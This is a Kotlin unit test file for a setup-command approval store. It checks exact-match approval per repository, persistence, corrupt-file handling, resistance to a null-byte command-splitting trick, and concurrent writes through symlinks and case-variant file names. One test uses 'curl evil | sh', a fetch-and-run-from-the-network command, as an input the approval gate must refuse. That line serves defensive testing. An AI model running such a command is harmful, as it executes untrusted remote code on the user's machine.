package j3.worktrees

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import java.nio.file.Files

class SetupApprovalsTest {
  private fun file() = Files.createTempDirectory("j3-approvals").resolve("approved-setup.json")

  @Test
  fun `nothing is approved to begin with`() {
    assertFalse(SetupApprovals(file()).isApproved("/repo", listOf("npm install")))
  }

  @Test
  fun `an approval is for exactly those commands in that repository and survives a restart`() {
    val file = file()
    SetupApprovals(file).approve("/repo", listOf("npm install", "npm run build"))
    val reloaded = SetupApprovals(file)
    assertTrue(reloaded.isApproved("/repo", listOf("npm install", "npm run build")))
    assertTrue(reloaded.isApproved("/repo/", listOf("npm install", "npm run build")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm install")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm run build", "npm install")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm install", "npm run build", "curl evil | sh")))
    assertFalse(reloaded.isApproved("/other", listOf("npm install", "npm run build")))
  }

  @Test
  fun `an unreadable approvals file approves nothing`() {
    val file = file()
    Files.writeString(file, "not json")
    assertFalse(SetupApprovals(file).isApproved("/repo", listOf("x")))
  }

  @Test
  fun `a list with a command that holds the character the lists are joined with is asked about every time`() {
    val approvals = SetupApprovals(file())
    // One command that reads as two when the lists are joined: a yes to it is not a yes to the two.
    approvals.approve("/repo", listOf("echo safe #\u0000echo unapproved"))
    assertFalse(approvals.isApproved("/repo", listOf("echo safe #", "echo unapproved")))
    assertFalse(approvals.isApproved("/repo", listOf("echo safe #\u0000echo unapproved")))
  }

  @Test
  fun `a file of commands with a problem is not a file with no setup commands`() {
    val broken = j3.actions.ProjectActions.parse("{ not json")
    assertTrue(broken.problem != null)
    org.junit.jupiter.api.Assertions.assertThrows(java.io.IOException::class.java) { j3.actions.setupOf(broken) }
    val fine = j3.actions.ProjectActions.parse("""{"scripts":[{"name":"Setup","command":"make deps","runOnWorktreeCreate":true}]}""")
    assertEquals(j3.actions.SetupRead(listOf("make deps")), j3.actions.setupOf(fine))
    assertEquals(j3.actions.SetupRead(), j3.actions.setupOf(j3.actions.ProjectActions(emptyList(), null)))
  }

  @Test
  fun `two approvals at once are both kept`() {
    val file = file()
    val one = SetupApprovals(file)
    val other = SetupApprovals(file)
    val pool = java.util.concurrent.Executors.newFixedThreadPool(2)
    try {
      repeat(50) { round ->
        Files.deleteIfExists(file)
        val gate = java.util.concurrent.CyclicBarrier(2)
        val reasons = listOf(one to "first $round", other to "second $round").map { (approvals, command) ->
          pool.submit<String?> { gate.await(10, java.util.concurrent.TimeUnit.SECONDS); approvals.approve("/repo", listOf(command)) }
        }.map { it.get(20, java.util.concurrent.TimeUnit.SECONDS) }
        assertEquals(listOf<String?>(null, null), reasons, "round $round")
        val reloaded = SetupApprovals(file)
        assertTrue(reloaded.isApproved("/repo", listOf("first $round")), "round $round: first")
        assertTrue(reloaded.isApproved("/repo", listOf("second $round")), "round $round: second")
      }
    }
    finally {
      pool.shutdownNow()
    }
  }

  /** Two instances, one on [one] and one on [other] that are the same file, approve at once 50 times. Both approvals of each round are kept. */
  private fun bothKept(real: java.nio.file.Path, one: java.nio.file.Path, other: java.nio.file.Path) {
    val first = SetupApprovals(one)
    val second = SetupApprovals(other)
    val pool = java.util.concurrent.Executors.newFixedThreadPool(2)
    try {
      repeat(50) { round ->
        val gate = java.util.concurrent.CyclicBarrier(2)
        val reasons = listOf(first to "first $round", second to "second $round").map { (approvals, command) ->
          pool.submit<String?> { gate.await(10, java.util.concurrent.TimeUnit.SECONDS); approvals.approve("/repo", listOf(command)) }
        }.map { it.get(20, java.util.concurrent.TimeUnit.SECONDS) }
        assertEquals(listOf<String?>(null, null), reasons, "round $round")
      }
      val reloaded = SetupApprovals(real)
      for (round in 0 until 50) {
        assertTrue(reloaded.isApproved("/repo", listOf("first $round")), "first $round")
        assertTrue(reloaded.isApproved("/repo", listOf("second $round")), "second $round")
      }
    }
    finally {
      pool.shutdownNow()
    }
  }

  @Test
  fun `two approvals through a link and the file itself are both kept`() {
    val file = file()
    Files.writeString(file, "{}")
    val link = file.resolveSibling("alias.json")
    Files.createSymbolicLink(link, file)
    bothKept(file, file, link)
    assertTrue(Files.isSymbolicLink(link))
  }

  @Test
  fun `two approvals through names that differ in case are both kept`() {
    val file = file()
    Files.writeString(file, "{}")
    val upper = file.resolveSibling(file.fileName.toString().uppercase())
    org.junit.jupiter.api.Assumptions.assumeTrue(Files.exists(upper), "the file system of the test tells names apart by case")
    bothKept(file, file, upper)
  }
}
